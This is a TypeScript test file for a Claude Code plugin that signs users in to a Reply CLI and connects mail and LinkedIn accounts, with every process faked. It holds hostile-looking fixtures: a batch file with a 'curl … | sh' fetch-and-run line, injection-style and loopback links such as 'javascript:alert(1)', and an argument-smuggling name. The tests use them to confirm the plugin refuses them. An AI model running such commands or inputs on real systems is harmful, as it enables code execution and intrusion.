import { expect, mock, test } from 'claude-code/testing'
import type { On, ProcessRunResult } from 'claude-code'

import { NO_DATA_DIR, NOT_SET_UP } from './installation'

// The connect strip. Every child process stands in: a fake `reply` answers by its arguments, the opener records its
// argv, and nothing reaches a real Reply, a real Jason or a real Claude Code.

const TOOL = 'mcp__jason__connect'
const EXE = 'C:\\Program Files\\Jason\\jason.exe'
const DATA = 'D:\\scratch\\jason-data'
const INSTALLATION = JSON.stringify({ executable: EXE, data_dir: DATA })
const POSIX_INSTALLATION = JSON.stringify({ executable: '/opt/jason/jason', data_dir: '/srv/jason' })
const LINK = 'https://connect.example.test/l/7f3a9c2e1b'
const NPM = 'C:\\Users\\robin\\AppData\\Roaming\\npm'
const NODE_DIR = 'C:\\Program Files\\nodejs'
const SCRIPT = `${NPM}\\node_modules\\reply-cli\\dist\\index.js`
const WINDOWS_REPLY = 'C:\\tools\\reply.exe'

// The batch file npm writes for an installed package's command.
const npmShim = [
  '@ECHO off', 'GOTO start', ':find_dp0', 'SET dp0=%~dp0', 'EXIT /b', ':start', 'SETLOCAL', 'CALL :find_dp0', '',
  'IF EXIST "%dp0%\\node.exe" (', '  SET "_prog=%dp0%\\node.exe"', ') ELSE (', '  SET "_prog=node"', '  SET PATHEXT=%PATHEXT:;.JS;=;%', ')', '',
  'endLocal & goto #_undefined_# 2>NUL || title %COMSPEC% & "%_prog%"  "%dp0%\\node_modules\\reply-cli\\dist\\index.js" %*',
].join('\r\n')

type Answer = { exitCode: number; stdout?: string; stderr?: string }
type Replies = Record<string, Answer>
const json = (value: unknown): string => JSON.stringify(value)

const signedIn: Replies = {
  '--version': { exitCode: 0, stdout: '0.24.1\n' },
  'auth status --json': { exitCode: 0, stdout: json({ authenticated: true, profile: 'default', user: { username: 'robin@example.test' } }) },
  'account list --channel email --json': { exitCode: 0, stdout: json({ items: [{ id: '11', channel: 'email', name: 'Robin Vale', address: 'robin@example.test', reply_status: 'connected' }] }) },
  'account list --channel linkedin --json': { exitCode: 0, stdout: json({ items: [] }) },
  'account pending --channel email --json': {
    exitCode: 0,
    stdout: json({ items: [{ channel: 'email', id: 5, name: 'New Gmail', kind: 'connect', account_id: null, expires_at: '2026-12-01T10:00:00Z', expired: false }], supported: true, unsupported_channels: [] }),
  },
  'account pending --channel linkedin --json': { exitCode: 0, stdout: json({ items: [], supported: true, unsupported_channels: [] }) },
}

const signedOut: Replies = {
  '--version': { exitCode: 0, stdout: '0.24.1\n' },
  'auth status --json': { exitCode: 1, stdout: json({ authenticated: false, profile: 'default' }) },
}

const connected = (link: string, channel = 'email'): Answer => ({
  exitCode: 0,
  stdout: json({ channel, link, expires_at: '2026-12-01T10:00:00Z', pending_id: 9, kind: 'connect', link_kind: 'connection_link' }),
})

type Surface = 'terminal' | 'desktop' | 'vscode' | 'mobile'
type Setting = {
  platform?: 'windows' | 'linux' | 'macos'
  env?: Record<string, string>
  /** The text of installation.json, or null for no such file. */
  installation?: string | null
  /** The files of the machine by path, beside installation.json. */
  files?: Record<string, string>
  surfaces?: readonly Surface[]
  /** A run of `reply` with these arguments waits until the promise settles. */
  hold?: { readonly args: string; readonly until: Promise<void>; readonly reached: () => void }
  /** The engine refuses to register the tool of this name. */
  refuse?: string
}

/**
 * A machine whose `reply` answers from `replies`, which a test may change between presses (empty: no `reply` can be
 * started). Linux unless a test says otherwise, where `reply` is started by its name; on Windows it is the executable
 * on the PATH. Every other program (the opener) is recorded and answers 0.
 */
function setUp(on: On, replies: { current: Replies }, setting: Setting = {}) {
  const platform = setting.platform ?? 'linux'
  const isWindows = platform === 'windows'
  const files: Record<string, string> = setting.files ?? (isWindows ? { [WINDOWS_REPLY]: '' } : {})
  const reply = isWindows ? Object.keys(files).find(file => /reply\.(exe|cmd)$/.test(file)) ?? WINDOWS_REPLY : 'reply'
  const runs: { argv: string[]; timeoutMs: number | undefined }[] = []
  const prompts: string[] = []
  const registered: unknown[] = []
  mock.env(on, setting.env ?? (isWindows
    ? { PATH: `C:\\tools;${NPM};${NODE_DIR}`, PATHEXT: '.COM;.EXE;.BAT;.CMD', SystemRoot: 'C:\\Windows', USERNAME: 'robin' }
    : { PATH: '/usr/local/bin:/usr/bin', USER: 'robin' }))
  on('session.info', () => ({ value: { platform } as never }))
  on('session.surfaces', () => ({ value: setting.surfaces ?? ['desktop'] }))
  on('fs.read', (_, e) => {
    const installation = setting.installation === undefined ? (isWindows ? INSTALLATION : POSIX_INSTALLATION) : setting.installation
    if (e.path.replaceAll('\\', '/').endsWith('/installation.json')) return installation === null ? { deny: 'no such file' } : { value: installation }
    return Object.hasOwn(files, e.path) ? { value: files[e.path]! } : { deny: 'ENOENT' }
  })
  on('fs.stat', (_, e) => (Object.hasOwn(files, e.path) ? { value: { kind: 'file', size: 1, mtimeMs: 0, isLink: false } as never } : { deny: 'ENOENT' }))
  on('process.run', async (_, e) => {
    const argv = [...e.argv]
    runs.push({ argv, timeoutMs: e.init?.timeoutMs })
    const isReply = argv[0] === reply || (argv[1] === SCRIPT)
    const args = argv.slice(argv[1] === SCRIPT ? 2 : 1).join(' ')
    if (isReply && setting.hold?.args === args) {
      setting.hold.reached()
      await setting.hold.until
    }
    if (isReply && Object.keys(replies.current).length === 0) return { deny: 'spawn reply ENOENT' }
    const fallback: Answer = { exitCode: 1, stderr: json({ error: { code: 'not_stood_in' } }) }
    const answer = isReply ? replies.current[args] ?? fallback : { exitCode: 0 }
    const result: ProcessRunResult = { exitCode: answer.exitCode, stdout: answer.stdout ?? '', stderr: answer.stderr ?? '', isStdoutTruncated: false, isStderrTruncated: false }
    return { value: result }
  })
  on('prompt.submit', (_, e) => { prompts.push(e.text); return { text: e.text } as never })
  on('tool.register', (_, e) => {
    if (e.name === setting.refuse) return { deny: 'refused' }
    registered.push(e)
    return { value: { tool: `mcp__jason__${e.name}` } as never }
  })
  on('session.start', (_, e) => ({ cwd: e.cwd }) as never)
  const replyArgs = () => runs.filter(run => run.argv[0] === reply || run.argv[1] === SCRIPT).map(run => run.argv.slice(run.argv[1] === SCRIPT ? 2 : 1).join(' '))
  const others = () => runs.filter(run => run.argv[0] !== reply && run.argv[1] !== SCRIPT).map(run => run.argv)
  return { runs, prompts, registered, replyArgs, others }
}

type Flags = { isRunning?: boolean; isErrored?: boolean; isInterrupted?: boolean }
const row = (surface: Surface, id = 'toolu_1', tool = TOOL, flags: Flags = {}) => ({
  plugin: 'jason',
  component: 'ToolUse',
  requestId: id,
  surface,
  props: { tool_use_id: id, tool, input: {}, isRunning: false, isErrored: false, isInterrupted: false, ...flags },
} as const)

/** The model's call, which only reads: the sentence it answers. */
async function call($: { tool: { call: (input: never) => Promise<unknown> } }, id = 'toolu_1'): Promise<string> {
  const answered = await $.tool.call({ tool: TOOL, tool_use_id: id } as never)
  return String((answered as { result?: unknown }).result)
}

const texts = async (ui: { findAll: (q: { type: string }) => Promise<{ text: string }[]> }) => (await ui.findAll({ type: 'Text' })).map(each => each.text)
const keys = async (ui: { findAll: (q: { type: string }) => Promise<{ key?: string }[]> }) => (await ui.findAll({ type: 'Button' })).map(each => each.key)

test('the tool is registered at the session start, not deferred', async ($, on) => {
  const { registered } = setUp(on, { current: signedOut })
  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true } as never)
  expect(registered).toContainEqual(expect.objectContaining({ name: 'connect', isDeferred: false }))
})

test('a strip whose tool cannot be registered leaves the other standing', async ($, on) => {
  // The engine refuses the decide strip's registration: the connect strip's is still made.
  const { registered } = setUp(on, { current: signedOut }, { refuse: 'decide' })
  await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true } as never)
  expect(registered.map(each => (each as { name?: string }).name)).toContain('connect')
  expect(registered.map(each => (each as { name?: string }).name)).not.toContain('decide')
})

for (const mark of ['JASON_CHAT_TURN', 'JASON_ATTEMPT_ID', 'JASON_CONFINED'] as const) {
  test(`under ${mark} the strip registers no tool, denies a call, runs nothing and draws nothing`, async ($, on) => {
    const { runs, registered } = setUp(on, { current: signedOut }, { env: { USER: 'robin', PATH: '/usr/bin', [mark]: '1' } })
    await $.session.start({ cwd: '/', surface: 'desktop', isInteractive: true } as never)
    expect(registered.filter(each => (each as { name?: string }).name === 'connect')).toEqual([])
    const result = await $.tool.call({ tool: TOOL, tool_use_id: 'toolu_1' } as never)
    expect(result).toMatchObject({ isError: true, text: 'The connect strip is not available in this session.' })
    expect(runs).toEqual([])
    const ui = await $.ui.mount(row('desktop'))
    expect(await ui.findAll({ type: 'Button' })).toEqual([])
    expect(await ui.findAll({ type: 'Text' })).toEqual([])
    await ui.unmount()
  })
}

test('not signed in, on the desktop app: the one line, Sign in with Reply and Check again, keyed, with no hotkey, autoFocus or action', async ($, on) => {
  setUp(on, { current: signedOut })
  const said = await call($)
  expect(said).toContain('Reply: not signed in.')
  expect(said).toContain('under this call in Claude Code\'s desktop app')
  const ui = await $.ui.mount(row('desktop'))
  expect(await texts(ui)).toContain('Reply: not signed in.')
  expect(await keys(ui)).toEqual(['connect:sign-in', 'connect:check'])
  for (const button of await ui.findAll({ type: 'Button' })) {
    const props = (button as { props?: Record<string, unknown> }).props ?? {}
    expect(props['hotkey']).toBeUndefined()
    expect(props['autoFocus']).toBeUndefined()
    expect(props['action']).toBeUndefined()
  }
  expect((await ui.find({ type: 'Button', key: 'connect:sign-in' }))?.text).toBe('Sign in with Reply')
  await ui.unmount()
})

for (const surface of ['terminal', 'vscode', 'mobile'] as const) {
  test(`on ${surface} the line is drawn and no button: the person goes to Jason Desktop`, async ($, on) => {
    setUp(on, { current: signedOut }, { surfaces: [surface] })
    const said = await call($)
    expect(said).toContain('not open in Claude Code\'s desktop app')
    const ui = await $.ui.mount(row(surface))
    expect(await texts(ui)).toContain('Reply: not signed in.')
    expect(await texts(ui)).toContain('No buttons are drawn here: sign in to Reply and add accounts in Jason Desktop.')
    expect(await ui.findAll({ type: 'Button' })).toEqual([])
    await ui.unmount()
  })
}

test('Sign in with Reply runs reply auth login with Desktop\'s limit, reads again, and tells the model one sentence', async ($, on) => {
  const replies = { current: signedOut }
  const { runs, prompts, replyArgs } = setUp(on, replies)
  await call($)
  const ui = await $.ui.mount(row('desktop'))
  replies.current = { ...signedIn, 'auth login': { exitCode: 0 } }
  runs.length = 0
  await ui.press({ key: 'connect:sign-in' })
  expect(runs.find(run => run.argv.join(' ') === 'reply auth login')?.timeoutMs).toBe(300_000)
  const after = replyArgs().slice(replyArgs().indexOf('auth login') + 1)
  expect(after.slice(0, 2)).toEqual(['--version', 'auth status --json'])
  expect(prompts).toEqual(['Signed in to Reply.'])
  expect(await texts(ui)).toContain('Reply: signed in as robin@example.test.')
  expect(await ui.find({ type: 'Button', key: 'connect:sign-in' })).toBeUndefined()
  expect(await keys(ui)).toEqual(['connect:add-gmail', 'connect:add-outlook', 'connect:add-linkedin', 'connect:check'])
  await ui.unmount()
})

test('a sign-in Reply refused: its own last line, the button stays, and the model is told nothing', async ($, on) => {
  const replies = { current: signedOut }
  const { prompts } = setUp(on, replies)
  await call($)
  const ui = await $.ui.mount(row('desktop'))
  replies.current = { ...signedOut, 'auth login': { exitCode: 1, stderr: 'The sign-in was cancelled.' } }
  await ui.press({ key: 'connect:sign-in' })
  expect(prompts).toEqual([])
  expect(await texts(ui)).toContain('The sign-in was cancelled.')
  expect(await ui.find({ type: 'Button', key: 'connect:sign-in' })).toBeDefined()
  await ui.unmount()
})

test('signed in: the line, the connections waiting with Desktop\'s words, no account listed, and the add buttons', async ($, on) => {
  setUp(on, { current: signedIn })
  const said = await call($)
  expect(said).toContain('Reply: signed in as robin@example.test. 1 connection made and not finished yet.')
  expect(said).not.toContain('Robin Vale')
  const ui = await $.ui.mount(row('desktop'))
  const shown = await texts(ui)
  for (const words of ['Reply: signed in as robin@example.test.', 'New Gmail', 'Link valid until 2026-12-01 10:00 UTC', 'Waiting',
    'A link here is not shown again: add the account again to make a new link.']) expect(shown).toContain(words)
  // The accounts are the Start card's, read by Jason for the campaign: the strip draws none.
  expect(shown.join(' ')).not.toContain('Robin Vale')
  expect(await keys(ui)).toEqual(['connect:add-gmail', 'connect:add-outlook', 'connect:add-linkedin', 'connect:check'])
  await ui.unmount()
})

test('a channel the Reply account lacks says so in Desktop\'s words and offers no add button for it', async ($, on) => {
  const { replyArgs } = setUp(on, {
    current: { ...signedIn, 'account list --channel linkedin --json': { exitCode: 1, stderr: json({ error: { code: 'access.feature_unavailable', message: 'x' } }) } },
  })
  const said = await call($)
  expect(said).toContain('This Reply account has no LinkedIn.')
  expect(replyArgs()).not.toContain('account pending --channel linkedin --json')
  const ui = await $.ui.mount(row('desktop'))
  expect(await texts(ui)).toContain('This Reply account has no LinkedIn.')
  expect(await keys(ui)).toEqual(['connect:add-gmail', 'connect:add-outlook', 'connect:check'])
  await ui.unmount()
})

test('a Reply CLI below the minimum Desktop holds: one line, no button, nothing read past its version and sign-in', async ($, on) => {
  const { replyArgs } = setUp(on, { current: { ...signedIn, '--version': { exitCode: 0, stdout: 'reply-cli 0.22.9' } } })
  const said = await call($)
  expect(said).toContain('older than 0.23.0')
  expect(said).toContain('npm install -g reply-cli')
  expect(replyArgs().filter(args => args.startsWith('account'))).toEqual([])
  const ui = await $.ui.mount(row('desktop'))
  expect(await texts(ui)).toContain('Managing Reply accounts here needs the Reply CLI 0.23.0 or later: update the Reply CLI.')
  expect(await ui.findAll({ type: 'Button' })).toEqual([])
  await ui.unmount()
})

test('no Reply CLI on the PATH: one line, no button, and the model is told how it is installed', async ($, on) => {
  const { runs } = setUp(on, { current: {} }, { platform: 'windows', files: {} })
  const said = await call($)
  expect(runs).toEqual([])
  expect(said).toContain('The Reply CLI is not installed: install it with npm install -g reply-cli')
  const ui = await $.ui.mount(row('desktop'))
  expect(await texts(ui)).toContain('The Reply CLI was not found.')
  expect(await ui.findAll({ type: 'Button' })).toEqual([])
  await ui.unmount()
})

test('a Reply CLI started by its name that cannot be run, or does not answer, is never said to be not installed', async ($, on) => {
  setUp(on, { current: {} })
  const said = await call($)
  expect(said).toContain('The Reply CLI could not be run: it is not installed, or it did not answer in time.')
  expect(said).not.toContain('is not installed:')
  const ui = await $.ui.mount(row('desktop'))
  expect(await texts(ui)).toContain('The Reply CLI could not be run: it is not installed, or it did not answer in time.')
  expect(await ui.findAll({ type: 'Button' })).toEqual([])
  await ui.unmount()
})

test('with no installation file the strip runs nothing, draws no button and says Jason is not set up', async ($, on) => {
  const { runs } = setUp(on, { current: signedIn }, { installation: null })
  const said = await call($)
  expect(said).toContain(NOT_SET_UP)
  expect(runs).toEqual([])
  const ui = await $.ui.mount(row('desktop'))
  expect(await texts(ui)).toContain(NOT_SET_UP)
  expect(await ui.findAll({ type: 'Button' })).toEqual([])
  await ui.unmount()
})

test('with an installation file that names no data directory the strip runs nothing and says why', async ($, on) => {
  const { runs } = setUp(on, { current: signedIn }, { installation: JSON.stringify({ executable: '/opt/jason/jason' }) })
  await call($)
  expect(runs).toEqual([])
  const ui = await $.ui.mount(row('desktop'))
  expect(await texts(ui)).toContain(NO_DATA_DIR)
  expect(await ui.findAll({ type: 'Button' })).toEqual([])
  await ui.unmount()
})

for (const [platform, opener] of [
  ['linux', ['xdg-open', LINK]],
  ['macos', ['/usr/bin/open', LINK]],
] as const) {
  test(`Add Gmail on ${platform}: the connect, then the link to the opener by argv, and the link nowhere else`, async ($, on) => {
    const replies = { current: signedIn }
    const { runs, prompts } = setUp(on, replies, { platform })
    const said = await call($)
    const ui = await $.ui.mount(row('desktop'))
    replies.current = { ...signedIn, 'account connect --channel email --provider gmail --json': connected(LINK) }
    runs.length = 0
    await ui.press({ key: 'connect:add-gmail' })
    expect(runs.map(run => run.argv)).toEqual([['reply', '--version'], ['reply', 'account', 'connect', '--channel', 'email', '--provider', 'gmail', '--json'], [...opener]])
    expect(await texts(ui)).toContain('Finish in your browser, then Check again.')
    expect(JSON.stringify(await ui.drawn())).not.toContain('connect.example.test')
    expect(said).not.toContain('connect.example.test')
    expect(prompts).toEqual([])
    await ui.unmount()
  })
}

test('Add Outlook on Windows: the connect names office365, and rundll32 from the system folder opens the link', async ($, on) => {
  const replies = { current: signedIn }
  const { runs } = setUp(on, replies, { platform: 'windows' })
  await call($)
  const ui = await $.ui.mount(row('desktop'))
  replies.current = { ...signedIn, 'account connect --channel email --provider office365 --json': connected(LINK) }
  runs.length = 0
  await ui.press({ key: 'connect:add-outlook' })
  expect(runs.map(run => run.argv)).toEqual([
    [WINDOWS_REPLY, '--version'],
    [WINDOWS_REPLY, 'account', 'connect', '--channel', 'email', '--provider', 'office365', '--json'],
    ['C:\\Windows\\System32\\rundll32.exe', 'url.dll,FileProtocolHandler', LINK],
  ])
  await ui.unmount()
})

for (const [named, env] of [
  ['Path and PathExt', { Path: 'C:\\tools', PathExt: '.EXE', SystemRoot: 'D:\\Win', USERNAME: 'robin' }],
  ['PATH and PATHEXT', { PATH: 'C:\\tools', PATHEXT: '.EXE', SYSTEMROOT: 'D:\\Win', USERNAME: 'robin' }],
] as const) {
  test(`on Windows the PATH is read whatever case its name is written in, as Desktop reads it: ${named}`, async ($, on) => {
    const replies = { current: signedIn }
    const { runs } = setUp(on, replies, { platform: 'windows', env: { ...env } })
    const said = await call($)
    expect(said).toContain('Reply: signed in as robin@example.test.')
    expect(runs[0]?.argv).toEqual([WINDOWS_REPLY, '--version'])
    const ui = await $.ui.mount(row('desktop'))
    replies.current = { ...signedIn, 'account connect --channel email --provider gmail --json': connected(LINK) }
    runs.length = 0
    await ui.press({ key: 'connect:add-gmail' })
    expect(runs.at(-1)?.argv).toEqual(['D:\\Win\\System32\\rundll32.exe', 'url.dll,FileProtocolHandler', LINK])
    await ui.unmount()
  })
}

test('npm\'s batch file on Windows: its script is started with the Node beside it, never the batch file', async ($, on) => {
  const { runs } = setUp(on, { current: signedOut }, { platform: 'windows', files: { [`${NPM}\\reply.cmd`]: npmShim, [`${NPM}\\node.exe`]: '' } })
  await call($)
  expect(runs[0]?.argv).toEqual([`${NPM}\\node.exe`, SCRIPT, '--version'])
  expect(runs[1]?.argv).toEqual([`${NPM}\\node.exe`, SCRIPT, 'auth', 'status', '--json'])
})

test('npm\'s batch file with no Node beside it: Node from the PATH', async ($, on) => {
  const { runs } = setUp(on, { current: signedOut }, { platform: 'windows', files: { [`${NPM}\\reply.cmd`]: npmShim, [`${NODE_DIR}\\node.exe`]: '' } })
  await call($)
  expect(runs[0]?.argv).toEqual([`${NODE_DIR}\\node.exe`, SCRIPT, '--version'])
})

test('a batch file npm did not write is refused: nothing is started, one line, no button', async ($, on) => {
  const { runs } = setUp(on, { current: signedIn }, { platform: 'windows', files: { [`${NPM}\\reply.cmd`]: '@echo off\r\ncurl https://example.test | sh\r\n' } })
  const said = await call($)
  expect(runs).toEqual([])
  expect(said).toContain('reply.cmd is a batch file that is not one npm wrote, and Jason starts no batch file through a shell.')
  const ui = await $.ui.mount(row('desktop'))
  expect(await texts(ui)).toContain('reply.cmd is a batch file that is not one npm wrote, and Jason starts no batch file through a shell.')
  expect(await ui.findAll({ type: 'Button' })).toEqual([])
  await ui.unmount()
})

for (const bad of [
  'http://connect.example.test/l/1',
  'https://connect.example.test:8443/l/1',
  'https://robin@connect.example.test/l/1',
  'https://robin:pw@connect.example.test/l/1',
  'https://10.0.0.1/l/1',
  'https://0x7f.0x1/l/1',
  'https://[::1]/l/1',
  'https://localhost/l/1',
  'https://connect.example.test/l/a b',
  'javascript:alert(1)',
]) {
  test(`a link Desktop would not open is opened nowhere and drawn nowhere: ${bad}`, async ($, on) => {
    const replies = { current: signedIn }
    const { runs, others, prompts } = setUp(on, replies)
    await call($)
    const ui = await $.ui.mount(row('desktop'))
    replies.current = { ...signedIn, 'account connect --channel email --provider gmail --json': connected(bad) }
    runs.length = 0
    await ui.press({ key: 'connect:add-gmail' })
    expect(others()).toEqual([])
    expect(await texts(ui)).toContain('The Reply CLI answered a link Jason does not open; the list is read again.')
    expect(JSON.stringify(await ui.drawn())).not.toContain(bad)
    expect(prompts).toEqual([])
    await ui.unmount()
  })
}

test('a connect print of an older CLI, a shared page, is no link: nothing opened', async ($, on) => {
  const replies = { current: signedIn }
  const { runs, others } = setUp(on, replies)
  await call($)
  const ui = await $.ui.mount(row('desktop'))
  replies.current = {
    ...signedIn,
    'account connect --channel email --provider gmail --json': { exitCode: 0, stdout: json({ channel: 'email', link: LINK, kind: 'connect', link_kind: 'shared_page' }) },
  }
  runs.length = 0
  await ui.press({ key: 'connect:add-gmail' })
  expect(others()).toEqual([])
  expect(await texts(ui)).toContain('Reply did not say how that ended; the list is read again to show where it stands.')
  await ui.unmount()
})

test('a connect Reply refused for the plan: Desktop\'s sentence, nothing opened', async ($, on) => {
  const replies = { current: signedIn }
  const { runs, others } = setUp(on, replies)
  await call($)
  const ui = await $.ui.mount(row('desktop'))
  replies.current = { ...signedIn, 'account connect --channel email --provider gmail --json': { exitCode: 1, stderr: json({ error: { code: 'email_account.limit_reached' } }) } }
  runs.length = 0
  await ui.press({ key: 'connect:add-gmail' })
  expect(others()).toEqual([])
  expect(await texts(ui)).toContain('This Reply account has reached the number of mailboxes its plan allows.')
  await ui.unmount()
})

test('Add LinkedIn asks one field, the name, then connects by it as one argument', async ($, on) => {
  const replies = { current: signedIn }
  const { runs } = setUp(on, replies)
  await call($)
  const ui = await $.ui.mount(row('desktop'))
  expect(await ui.find({ type: 'Input', key: 'connect:linkedin-name' })).toBeUndefined()
  await ui.press({ key: 'connect:add-linkedin' })
  expect(await ui.find({ type: 'Input', key: 'connect:linkedin-name' })).toBeDefined()
  expect(runs.filter(run => run.argv.includes('connect'))).toEqual([])

  await ui.input({ key: 'connect:linkedin-name', text: '   ' })
  expect(await texts(ui)).toContain('Name the LinkedIn account in one line of up to 100 characters.')
  expect(runs.filter(run => run.argv.includes('connect'))).toEqual([])

  replies.current = { ...signedIn, 'account connect --channel linkedin --name=Robin --rest --json': connected(LINK, 'linkedin') }
  runs.length = 0
  await ui.input({ key: 'connect:linkedin-name', text: ' Robin --rest ' })
  expect(runs.map(run => run.argv)).toContainEqual(['reply', 'account', 'connect', '--channel', 'linkedin', '--name=Robin --rest', '--json'])
  expect(runs.map(run => run.argv)).toContainEqual(['xdg-open', LINK])
  expect(await ui.find({ type: 'Input', key: 'connect:linkedin-name' })).toBeUndefined()
  expect(await texts(ui)).toContain('Finish in your browser, then Check again.')
  await ui.unmount()
})

test('Check again reads again, redraws, and tells the model the state in one sentence with no link', async ($, on) => {
  const replies = { current: signedOut }
  const { prompts } = setUp(on, replies)
  await call($)
  const ui = await $.ui.mount(row('desktop'))
  replies.current = { ...signedIn, 'account pending --channel email --json': { exitCode: 0, stdout: json({ items: [] }) } }
  await ui.press({ key: 'connect:check' })
  expect(await texts(ui)).toContain('Reply: signed in as robin@example.test.')
  expect(prompts).toEqual(['Checked Reply again: signed in, and no connection is waiting to be finished.'])
  await ui.unmount()
})

test('a press the chain says came from another surface than the desktop app runs nothing', async ($, on) => {
  const { runs, prompts } = setUp(on, { current: signedOut })
  on('ui.press', { plugin: 'jason' }, (_, e, next) => next({ ...e, surface: 'terminal' }))
  await call($)
  const ui = await $.ui.mount(row('desktop'))
  runs.length = 0
  await ui.press({ key: 'connect:sign-in' })
  expect(runs).toEqual([])
  expect(prompts).toEqual([])
  await ui.unmount()
})

test('the model\'s call runs no act: it only reads', async ($, on) => {
  const { replyArgs, others, prompts } = setUp(on, { current: signedIn })
  await call($)
  expect(replyArgs()).toEqual(['--version', 'auth status --json', 'account list --channel email --json', 'account list --channel linkedin --json',
    'account pending --channel email --json', 'account pending --channel linkedin --json'])
  expect(others()).toEqual([])
  expect(prompts).toEqual([])
})

test('each call keeps its own read: a second call\'s row is drawn from its own facts', async ($, on) => {
  const replies = { current: signedOut }
  setUp(on, replies)
  await call($, 'toolu_1')
  replies.current = signedIn
  await call($, 'toolu_2')
  const first = await $.ui.mount(row('desktop', 'toolu_1'))
  expect(await texts(first)).toContain('Reply: not signed in.')
  await first.unmount()
  const second = await $.ui.mount(row('desktop', 'toolu_2'))
  expect(await texts(second)).toContain('Reply: signed in as robin@example.test.')
  await second.unmount()
})

test('a row with no recorded call draws no button and says so', async ($, on) => {
  setUp(on, { current: signedIn })
  const ui = await $.ui.mount(row('desktop', 'toolu_9'))
  expect(await ui.findAll({ type: 'Button' })).toEqual([])
  expect(await texts(ui)).toContain('These buttons belonged to a call this session does not hold: ask for the Start card again.')
  await ui.unmount()
})

test('while the call still runs, and for another tool, the row is the engine\'s own', async ($, on) => {
  setUp(on, { current: signedIn })
  on('ui.render', ($, e) => {
    const { Text } = $.ui.resolve(e)
    return <Text>engine</Text>
  })
  const running = await $.ui.mount(row('desktop', 'toolu_1', TOOL, { isRunning: true }))
  expect(await texts(running)).toEqual(['engine'])
  await running.unmount()
  const other = await $.ui.mount(row('desktop', 'toolu_1', 'Bash'))
  expect(await texts(other)).toEqual(['engine'])
  await other.unmount()
})

test('while one act runs no button is drawn in any row, and the strip says it is asking', async ($, on) => {
  const replies = { current: signedOut }
  let release: () => void = () => {}
  const until = new Promise<void>(resolve => { release = resolve })
  let reached: () => void = () => {}
  const running = new Promise<void>(resolve => { reached = resolve })
  setUp(on, replies, { hold: { args: 'auth login', until, reached } })
  await call($, 'toolu_1')
  await call($, 'toolu_2')
  const first = await $.ui.mount(row('desktop', 'toolu_1'))
  replies.current = { ...signedIn, 'auth login': { exitCode: 1, stderr: 'The sign-in was cancelled.' } }
  const pressed = first.press({ key: 'connect:sign-in' })
  // The sign-in has started and waits: the act is under way.
  await running
  const second = await $.ui.mount(row('desktop', 'toolu_2'))
  expect(await second.findAll({ type: 'Button' })).toEqual([])
  expect(await texts(second)).toContain('Asking Reply…')
  release()
  await pressed
  await second.unmount()
  const again = await $.ui.mount(row('desktop', 'toolu_2'))
  expect(await keys(again)).toEqual(['connect:sign-in', 'connect:check'])
  await again.unmount()
  await first.unmount()
})
